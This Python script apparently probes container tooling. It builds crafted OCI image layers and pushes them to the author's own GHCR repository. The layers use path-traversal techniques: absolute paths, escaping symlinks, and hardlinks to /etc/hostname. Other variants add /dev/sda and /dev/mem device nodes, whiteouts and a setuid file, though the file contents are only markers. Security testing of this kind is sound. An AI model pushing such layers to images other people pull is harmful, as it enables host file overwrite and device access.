"""Runs in GitHub Actions: push a hand-crafted raw OCI layer variant onto our public GHCR image.

Variant selected by EVIL_VARIANT env: abs | symlink | hardlink | misc | xattr.
Pushes tag evil-<variant>.
"""
import copy
import gzip
import hashlib
import io
import json
import os
import tarfile

import requests

VARIANT = os.environ.get('EVIL_VARIANT', 'abs')
TAG = 'OCI_EVIL_' + VARIANT.upper()
REPO = os.environ.get('GITHUB_REPOSITORY', 'obscuredeer/oci-layer-probe').lower()
ACTOR = os.environ.get('GITHUB_ACTOR', 'obscuredeer')
GH_TOKEN = os.environ['GH_TOKEN']


def make_tar():
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode='w', format=tarfile.PAX_FORMAT) as tf:
        def add(name, data=b'', typ=tarfile.REGTYPE, linkname='', mode=0o644,
                major=None, minor=None, pax=None):
            ti = tarfile.TarInfo(name)
            ti.mtime = 0
            ti.uid = 0
            ti.gid = 0
            ti.mode = mode
            ti.type = typ
            if pax:
                ti.pax_headers = dict(pax)
            if typ == tarfile.REGTYPE:
                ti.size = len(data)
                tf.addfile(ti, io.BytesIO(data))
            else:
                ti.linkname = linkname
                if major is not None:
                    ti.devmajor = major
                    ti.devminor = minor
                tf.addfile(ti)

        if VARIANT == 'abs':
            add('/oci_evil_abs_%s.txt' % TAG, b'ABS\n')
            add('oci_evil_absrel_%s.txt' % TAG, b'ABSREL\n')
        elif VARIANT == 'symlink':
            add('oci_evil_sl', typ=tarfile.SYMTYPE, linkname='/', mode=0o777)
            add('oci_evil_sl/tmp/oci_evil_slchild_%s.txt' % TAG, b'SLCHILD\n')
            add('oci_evil_sl2', typ=tarfile.SYMTYPE, linkname='../../../../tmp', mode=0o777)
            add('oci_evil_sl2/oci_evil_sl2child_%s.txt' % TAG, b'SL2CHILD\n')
            add('oci_evil_marker_%s.txt' % TAG, b'MARK\n')
        elif VARIANT == 'hardlink':
            add('oci_evil_hlsrc_%s.txt' % TAG, b'HLDATA\n')
            add('oci_evil_hl_in', typ=tarfile.LNKTYPE, linkname='oci_evil_hlsrc_%s.txt' % TAG)
            add('oci_evil_hl_out', typ=tarfile.LNKTYPE, linkname='../../../../etc/hostname')
            add('oci_evil_hl_abs', typ=tarfile.LNKTYPE, linkname='/etc/hostname')
        elif VARIANT == 'misc':
            add('oci_evil_dev_sda', typ=tarfile.BLKTYPE, mode=0o666, major=8, minor=0)
            add('oci_evil_dev_mem', typ=tarfile.CHRTYPE, mode=0o666, major=1, minor=1)
            add('oci_evil_fifo', typ=tarfile.FIFOTYPE, mode=0o660)
            add('oci_evil_white', typ=tarfile.DIRTYPE, mode=0o755)
            add('oci_evil_white/.wh.victim', b'')
            add('oci_evil_white/.wh..wh..opq', b'')
            add('oci_evil_dup.txt', b'FIRST\n')
            add('oci_evil_dup.txt', b'LAST\n')
            add('oci_evil_marker_%s.txt' % TAG, b'MARK\n')
        elif VARIANT == 'xattr':
            add('oci_evil_xattr.txt', b'XATTR\n',
                pax={'SCHILY.xattr.user.oci_evil': 'yes'})
            add('oci_evil_setuid', b'#!/bin/sh\necho SETUID_EUID=$(id -u)\n', mode=0o4755)
        else:
            raise SystemExit('unknown variant ' + VARIANT)
    return buf.getvalue()


def upload(sess, base, data):
    r = sess.post(base + '/blobs/uploads/', timeout=30)
    if r.status_code != 202:
        raise SystemExit('upload init failed: %s %s' % (r.status_code, r.text[:300]))
    loc = r.headers['location']
    if loc.startswith('/'):
        loc = 'https://ghcr.io' + loc
    r = sess.patch(loc, data=data, headers={'Content-Type': 'application/octet-stream'}, timeout=120)
    loc2 = r.headers.get('location') or loc
    if loc2.startswith('/'):
        loc2 = 'https://ghcr.io' + loc2
    dg = 'sha256:' + hashlib.sha256(data).hexdigest()
    sep = '&' if '?' in loc2 else '?'
    r = sess.put(loc2 + sep + 'digest=' + dg, data=b'',
                 headers={'Content-Type': 'application/octet-stream'}, timeout=120)
    print('upload put', r.status_code, r.headers.get('docker-content-digest'))
    if r.status_code not in (200, 201):
        raise SystemExit('upload put failed ' + r.text[:200])
    return dg


def main():
    sess = requests.Session()
    tr = sess.get('https://ghcr.io/token',
                  params={'service': 'ghcr.io', 'scope': 'repository:%s:pull,push' % REPO},
                  auth=(ACTOR, GH_TOKEN), timeout=30)
    tr.raise_for_status()
    sess.headers.update({'Authorization': 'Bearer ' + tr.json()['token']})
    base = 'https://ghcr.io/v2/' + REPO
    accept = ('application/vnd.oci.image.index.v1+json, application/vnd.oci.image.manifest.v1+json, '
              'application/vnd.docker.distribution.manifest.v2+json')
    idx = sess.get(base + '/manifests/main', headers={'Accept': accept}, timeout=30).json()
    sel = [m for m in idx['manifests'] if (m.get('platform') or {}).get('architecture') == 'amd64'][0]
    man = sess.get(base + '/manifests/' + sel['digest'],
                   headers={'Accept': 'application/vnd.oci.image.manifest.v1+json'}, timeout=30).json()
    cfg = json.loads(sess.get(base + '/blobs/' + man['config']['digest'], timeout=30).content)

    tar_bytes = make_tar()
    gz = gzip.compress(tar_bytes, mtime=0)
    diff = 'sha256:' + hashlib.sha256(tar_bytes).hexdigest()
    layer_digest = upload(sess, base, gz)
    cfg['rootfs']['diff_ids'].append(diff)
    cfg.setdefault('history', []).append({'created': '2026-12-26T00:00:00Z',
                                           'created_by': 'evil variant ' + VARIANT})
    newcfg = json.dumps(cfg, separators=(',', ':')).encode()
    cfg_digest = upload(sess, base, newcfg)

    nm = copy.deepcopy(man)
    nm['config'] = {'mediaType': man['config'].get('mediaType', 'application/vnd.oci.image.config.v1+json'),
                    'size': len(newcfg), 'digest': cfg_digest}
    nm['layers'].append({'mediaType': 'application/vnd.oci.image.layer.v1.tar+gzip',
                         'digest': layer_digest, 'size': len(gz)})
    tag = 'evil-' + VARIANT
    r = sess.put(base + '/manifests/' + tag, data=json.dumps(nm).encode(),
                 headers={'Content-Type': 'application/vnd.oci.image.manifest.v1+json'}, timeout=30)
    print('PUT', tag, r.status_code, r.text[:200])
    print('DONE', VARIANT, layer_digest)

if __name__ == '__main__':
    main()
